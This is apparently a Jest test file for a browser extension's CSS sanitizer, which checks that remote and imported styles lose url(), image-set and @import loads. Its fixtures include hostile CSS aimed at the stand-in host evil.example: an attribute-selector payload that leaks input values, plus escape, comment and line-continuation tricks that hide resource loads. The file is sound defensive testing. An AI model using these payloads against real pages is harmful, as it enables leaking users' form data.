import {
  hasExternalResources,
  sanitizeImportedStyleCode,
  sanitizeRemoteCss,
} from "./cssSanitize";

// 預設訂閱規則（cocogo-rules_v2.json）實際使用的 injectCss：只有版面修正，不可被改動
const DEFAULT_SUBSCRIPTION_CSS = `.ytLockupMetadataViewModelStandard.ytLockupMetadataViewModelRichGridLegacyTypography .ytLockupMetadataViewModelTitle {
  -webkit-line-clamp: unset;
  max-height: none;
  height: auto;
}

.yt-horizontal-list-renderer+cocogo-t {
  display: none;
}`;

// 解開 CSS 跳脫字元後，是否還留有會載入外部資源的寫法
const loadsResources = (css) => {
  const decoded = css
    .replace(/\\([0-9a-f]{1,6})\s?/gi, (_, hex) =>
      String.fromCodePoint(parseInt(hex, 16))
    )
    .replace(/\\(.)/g, "$1")
    .replace(/\/\*[\s\S]*?\*\//g, "");
  return /(?:url|src|image|image-set)\s*\(|@import/i.test(decoded);
};

describe("sanitizeRemoteCss keeps plain CSS", () => {
  test("the default subscription's layout fixes are untouched", () => {
    expect(sanitizeRemoteCss(DEFAULT_SUBSCRIPTION_CSS)).toBe(
      DEFAULT_SUBSCRIPTION_CSS
    );
  });

  test.each([
    "p { line-height: 1.8; }",
    ".md\\:flex { display: flex; }",
    'q::before { content: "\\201C"; }',
    'a::after { content: "see url(x) for details"; }',
    "@media (max-width: 600px) { .a { color: red !important; } }",
    "@font-face { font-family: X; src: local(Arial); }",
    ".a { background-image: linear-gradient(red, blue); }",
    "/* url(https://example.com/a.png) */ .a { color: red; }",
    ".a { transform: translate(1px, 2px); --gap: calc(1em + 2px); }",
  ])("%s is kept as is", (css) => {
    expect(sanitizeRemoteCss(css)).toBe(css);
  });
});

describe("sanitizeRemoteCss removes external resources", () => {
  test.each([
    [".a { background: url(https://evil.example/a.png) no-repeat; }"],
    ['.a { background: url("https://evil.example/a.png"); }'],
    [".a { background: url( 'https://evil.example/a.png' ); }"],
    [".a { background: URL(https://evil.example/a.png); }"],
    ['input[value^="a"] { background: url(https://evil.example/?v=a); }'],
    [".a { list-style: url(data:image/png;base64,AAAA); }"],
    ['.a { background: image-set("a.png" 1x, "b.png" 2x); }'],
    [".a { background: -webkit-image-set(url(a.png) 1x); }"],
    ['.a { background: image("https://evil.example/a.png"); }'],
    ['.a { background: src("https://evil.example/a.png"); }'],
    ["@font-face { font-family: X; src: url(https://evil.example/f.woff2); }"],
    [".a { cursor: url(https://evil.example/c.cur), auto; }"],
    [".a { --bg: url(https://evil.example/a.png); }"],
    [".a { mask: url(#local-svg-mask); }"],
  ])("%s", (css) => {
    const result = sanitizeRemoteCss(css);

    expect(loadsResources(result)).toBe(false);
    expect(result).not.toContain("evil.example");
    // 選擇器與其他宣告保留
    expect(result.split("{")[0]).toBe(css.split("{")[0]);
  });

  test("a resource is replaced with none so the rest of the declaration stays valid", () => {
    expect(
      sanitizeRemoteCss(".a { background: url(x.png) no-repeat; color: red; }")
    ).toBe(".a { background: none no-repeat; color: red; }");
  });

  test.each([
    '@import "https://evil.example/a.css";\n.a { color: red; }',
    "@import url(https://evil.example/a.css) screen;\n.a { color: red; }",
    "@IMPORT 'https://evil.example/a.css';\n.a { color: red; }",
    '@import/**/"https://evil.example/a.css";\n.a { color: red; }',
  ])("drops the @import statement: %p", (css) => {
    expect(sanitizeRemoteCss(css)).toBe("\n.a { color: red; }");
  });

  test("an @import without a semicolon is dropped to the end", () => {
    expect(sanitizeRemoteCss('.a { color: red; }\n@import "x.css"')).toBe(
      ".a { color: red; }\n"
    );
  });
});

describe("sanitizeRemoteCss is not fooled by escapes, comments or broken syntax", () => {
  test.each([
    ".a { background: u\\72l(https://evil.example/a.png); }",
    ".a { background: \\75 rl(https://evil.example/a.png); }",
    ".a { background: \\url(https://evil.example/a.png); }",
    ".a { background: ur\\l(https://evil.example/a.png); }",
    ".a { background: image\\2d set('https://evil.example/a.png' 1x); }",
    '@\\69mport "https://evil.example/a.css";',
    '@\\49 MPORT "https://evil.example/a.css";',
  ])("escaped names: %p", (css) => {
    const result = sanitizeRemoteCss(css);

    expect(loadsResources(result)).toBe(false);
    expect(result).not.toContain("evil.example");
  });

  test("an escaped quote does not hide a resource after the string", () => {
    const css =
      'q::before { content: "\\""; } .a { background: u\\72l(https://evil.example/a.png); }';

    expect(sanitizeRemoteCss(css)).not.toContain("evil.example");
  });

  test("a comment between letters cannot be removed to form url(", () => {
    const css = ".a { background: ur/**/l(https://evil.example/a.png); }";
    const result = sanitizeRemoteCss(css);

    // 註解原樣保留：瀏覽器把 ur 與 l( 視為兩個記號，不會載入任何東西
    expect(result).toBe(css);
  });

  test("removing one url( cannot assemble another", () => {
    const result = sanitizeRemoteCss(
      ".a { background: url(x)url(https://evil.example/a.png); }"
    );

    expect(result).toBe(".a { background: nonenone; }");
  });

  test("a longer name that merely contains url is an unknown function and stays", () => {
    // 瀏覽器把 uurl( 與 rl( 都視為不認得的函式，不會載入任何東西
    const css = ".a { background: uurl(x)rl(https://evil.example/a.png); }";

    expect(sanitizeRemoteCss(css)).toBe(css);
  });

  test("an unterminated url( removes everything after it", () => {
    expect(
      sanitizeRemoteCss(".a { color: red; background: url(https://evil.example")
    ).toBe(".a { color: red; background: none");
  });

  // 瀏覽器先把 \r\n、\r、\f 都換成 \n（CSS Syntax 3.3）；「\」接換行在字串裡是續行，字串不會結束
  test.each([
    ["\r\n", "CRLF"],
    ["\r", "CR"],
    ["\n", "LF"],
    ["\f", "FF"],
  ])(
    "a backslash before %#: %s continues the string, so the url() after it is still found",
    (newline) => {
      const continued = `p::before{content:"x\\${newline}" url(//evil.example/leak.png)}`;
      const hidden = `p{font-family:"\\${newline}";background:url(//evil.example/1)}`;

      expect(sanitizeRemoteCss(continued)).not.toContain("evil.example");
      expect(sanitizeRemoteCss(hidden)).not.toContain("evil.example");
    }
  );

  test("line endings are normalised the way the browser reads them", () => {
    expect(sanitizeRemoteCss(".a {\r\n  color: red;\r}\f")).toBe(
      ".a {\n  color: red;\n}\n"
    );
  });

  test("a NUL character is read as U+FFFD, like the browser does", () => {
    expect(sanitizeRemoteCss(".a\0b { color: red; }")).toBe(
      ".a\uFFFDb { color: red; }"
    );
  });

  test.each([undefined, null, 42, {}])("treats %p as no CSS", (value) => {
    expect(sanitizeRemoteCss(value)).toBe("");
  });
});

describe("hasExternalResources", () => {
  test.each([
    "p { background: url(https://evil.example/a.png) }",
    "p { background: u\\72l(https://evil.example/a.png) }",
    '@import "https://evil.example/a.css";',
    "p {\r\n  background: url(https://evil.example/a.png);\r\n}",
  ])("finds what sanitizeRemoteCss removes: %j", (css) => {
    expect(hasExternalResources(css)).toBe(true);
  });

  // 換行和 NUL 會被 sanitizeRemoteCss 換掉，但那不是「載入外部檔案」，不能這樣告訴使用者
  test.each([
    "",
    "p { color: red }",
    "p {\r\n  color: red;\r\n}",
    "p { color: red }\f",
    "p { color: red }\0",
    'p::before { content: "url(not a file)" }',
    undefined,
    null,
    5,
  ])("nothing to report: %j", (css) => {
    expect(hasExternalResources(css)).toBe(false);
  });
});

describe("sanitizeImportedStyleCode (translation styles from an imported settings file)", () => {
  test.each([
    "color: red; font-weight: bold;",
    'font-family: "Noto Sans TC", sans-serif;',
    "color: #333;\n&:hover {\n  color: #111;\n}",
    'content: "}";',
  ])("keeps ordinary style code: %p", (css) => {
    expect(sanitizeImportedStyleCode(css)).toBe(css);
  });

  test("removes external resources like sanitizeRemoteCss", () => {
    const result = sanitizeImportedStyleCode(
      "color: red; background: url(//evil.example/x.png);"
    );

    expect(result).toBe("color: red; background: none;");
  });

  test("comments become a space, so dropping them later cannot join two words", () => {
    // @emotion/css 組 CSS 時會刪掉註解；先換成空白，ur 與 l( 就不會被接起來
    expect(sanitizeImportedStyleCode("a: ur/**/l(x); b: 1px/* c */2px;")).toBe(
      "a: ur l(x); b: 1px 2px;"
    );
  });

  test("a comment inside a string is text, not a comment", () => {
    expect(sanitizeImportedStyleCode('content: "/* x */";')).toBe(
      'content: "/* x */";'
    );
  });

  test("a stray closing brace cannot leave the style's own class", () => {
    expect(sanitizeImportedStyleCode("color: red;} p { color: blue; }")).toBe(
      "color: red; p { color: blue; }"
    );
  });

  test("an unclosed block is closed at the end", () => {
    expect(sanitizeImportedStyleCode("&:hover { color: red;")).toBe(
      "&:hover { color: red;\n\n}"
    );
  });

  test.each([undefined, null, 42])("treats %p as no CSS", (value) => {
    expect(sanitizeImportedStyleCode(value)).toBe("");
  });
});
